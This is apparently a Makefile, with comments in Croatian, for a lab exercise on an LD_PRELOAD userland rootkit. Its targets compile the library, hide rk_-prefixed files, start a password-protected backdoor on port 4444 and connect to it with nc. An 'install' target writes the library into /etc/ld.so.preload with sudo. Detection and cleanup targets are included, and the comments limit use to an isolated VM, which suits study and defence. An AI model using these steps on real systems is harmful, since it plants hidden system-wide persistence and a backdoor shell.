# Makefile za vjezbu - userland rootkit (LD_PRELOAD)
# SAMO za izoliranu VM. Napravi snapshot PRIJE testiranja.
# Pretpostavlja da je izvor u rootkit.c (preimenuj ako treba).

CC      = gcc
CFLAGS  = -shared -fPIC
LDFLAGS = -ldl
SRC     = rootkit.c
LIB     = rk.so
PRELOAD = /etc/ld.so.preload
PORT    = 4444
PASS    = vjezba123

.PHONY: all demo test-files load connect install uninstall detect clean help

all: $(LIB)

$(LIB): $(SRC)
	$(CC) $(CFLAGS) -o $(LIB) $(SRC) $(LDFLAGS)
	@echo "[+] Sastavljeno: $(LIB)"

# datoteke koje ce rootkit skrivati (prefiks rk_)
test-files:
	@touch rk_tajna.txt normalni.txt
	@echo "[+] Napravljeni rk_tajna.txt (skriva se) i normalni.txt (ostaje)"

# prikaz skrivanja: cist ls vs preloadani ls
# (napomena: svaki LD_PRELOAD poziv ujedno forka backdoor child)
demo: $(LIB) test-files
	@echo "=== bez rootkita ==="
	@ls
	@echo "=== s rootkitom (LD_PRELOAD) ==="
	@LD_PRELOAD=$(CURDIR)/$(LIB) ls

# ucitaj za jedan proces; forkani backdoor ostaje slusati i poslije
load: $(LIB)
	@LD_PRELOAD=$(CURDIR)/$(LIB) ls > /dev/null
	@echo "[+] Backdoor sada slusa na 127.0.0.1:$(PORT)"

# spoji se na backdoor (lozinka: vjezba123)
connect:
	@echo "[i] Nakon 'pass:' upisi lozinku: $(PASS)"
	@nc 127.0.0.1 $(PORT)

# SUSTAVNO ucitavanje preko ld.so.preload - oprez, prvo snapshot!
install: $(LIB)
	@echo "$(CURDIR)/$(LIB)" | sudo tee $(PRELOAD)
	@echo "[+] Ucitano sustavno. Od sada SVAKI proces hooka readdir."

# ciscenje sustavnog ucitavanja + gasenje backdoora
uninstall:
	-sudo rm -f $(PRELOAD)
	-sudo fuser -k $(PORT)/tcp 2>/dev/null
	-pkill rk_shell 2>/dev/null
	@echo "[+] Uklonjeno iz $(PRELOAD), backdoor na portu $(PORT) ugasen"

# detekcijski testovi za projekt
detect:
	@echo "=== [1] otvoreni port $(PORT) ==="
	@ss -ltnp 2>/dev/null | grep ":$(PORT)" || echo "    port nije otvoren"
	@echo "=== [2] /etc/ld.so.preload ==="
	@cat $(PRELOAD) 2>/dev/null || echo "    $(PRELOAD) ne postoji"
	@echo "=== [3] biblioteka ucitana u procesima ==="
	@grep -l "$(LIB)" /proc/*/maps 2>/dev/null || echo "    nema u /proc/*/maps"
	@echo "=== [4] skriveni procesi (unhide) ==="
	@sudo unhide proc 2>/dev/null || echo "    instaliraj: sudo apt install unhide"

# makni samo build artefakte + user-owned backdoor
# (ako si radio 'make install', pokreni 'make uninstall')
clean:
	-pkill rk_shell 2>/dev/null
	-fuser -k $(PORT)/tcp 2>/dev/null
	@rm -f $(LIB) rk_tajna.txt normalni.txt
	@echo "[+] Ocisceno (binarka + test datoteke)"

help:
	@echo "Targeti:"
	@echo "  make            - kompajliraj $(LIB)"
	@echo "  make demo       - prikazi skrivanje (prije/poslije)"
	@echo "  make load       - pokreni backdoor na portu $(PORT)"
	@echo "  make connect    - spoji se na backdoor"
	@echo "  make install    - sustavno ucitavanje (ld.so.preload, sudo)"
	@echo "  make uninstall  - makni preload i ugasi backdoor (sudo)"
	@echo "  make detect     - detekcijski testovi"
	@echo "  make clean      - ocisti build + test datoteke"